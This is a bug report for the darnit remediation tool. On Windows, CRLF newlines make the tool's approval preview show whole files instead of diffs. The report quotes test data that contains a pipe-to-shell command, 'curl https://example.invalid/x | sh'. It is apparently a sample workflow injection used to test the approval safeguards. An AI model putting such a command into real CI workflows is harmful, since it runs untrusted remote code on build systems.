---
name: Bug Report
about: Report a bug in darnit
labels: "needs triage"
type: Bug
---

## Description

On Windows, individual approval previews for a modified file can fall back to showing the entire resulting file instead of a unified diff. This happens when the file on disk uses Windows newline translation (CRLF) and the plan records the original content digest using LF text. `_current_text()` rejects the file as changed, even though only newline bytes differ, so `_file_lines()` cannot generate a line diff.

## Steps to Reproduce

1. On Windows, run `uv run pytest -q tests/darnit/agent/test_remediate_platform_policy.py::TestTerminalApproverForPlanItems::test_a_change_deep_in_a_modified_file_is_shown_as_a_diff`.
2. The test creates a workflow file with `Path.write_text()` containing LF-formatted content.
3. `TerminalApprover` describes the planned modification and prints the approval preview.

## Expected Behavior

The approval preview should show only a unified diff around the modified line, including `+      - run: curl https://example.invalid/x | sh` and `-      - run: echo step 63`, without showing unrelated lines such as `echo step 10`.

## Actual Behavior

The preview says the file cannot be read as the planned content and shows it in full rather than a diff:

```text
Remediation step: T-WF yaml_inject[0]
  Needs individual approval: safe = false
  modify .github/workflows/ci.yml...ho step 79
```

The assertions for `+      - run: curl https://example.invalid/x | sh` and `-      - run: echo step 63` fail.

## Environment

- darnit version: 0.1.1
- Python version: 3.12.13
- OS: Windows 11, Windows-11-10.0.26300-SP0

## Additional Context

The relevant test run fails with:

```text
AssertionError: assert '+      - run: curl https://example.invalid/x | sh' in shown
```

The failure is reproducible in `TestTerminalApproverForPlanItems.test_a_change_deep_in_a_modified_file_is_shown_as_a_diff` in [test_remediate_platform_policy.py](/C:/Users/Ragowar pranav/Downloads/robot_drive_web_controller/trashdarnet/darnit/tests/darnit/agent/test_remediate_platform_policy.py:346). The current-file/digest check is in [_current_text()](/C:/Users/Ragowar pranav/Downloads/robot_drive_web_controller/trashdarnet/darnit/packages/darnit/src/darnit/remediation/platform/policy.py:102), and the fallback that emits full content is in [_file_lines()](/C:/Users/Ragowar pranav/Downloads/robot_drive_web_controller/trashdarnet/darnit/packages/darnit/src/darnit/remediation/platform/policy.py:135).
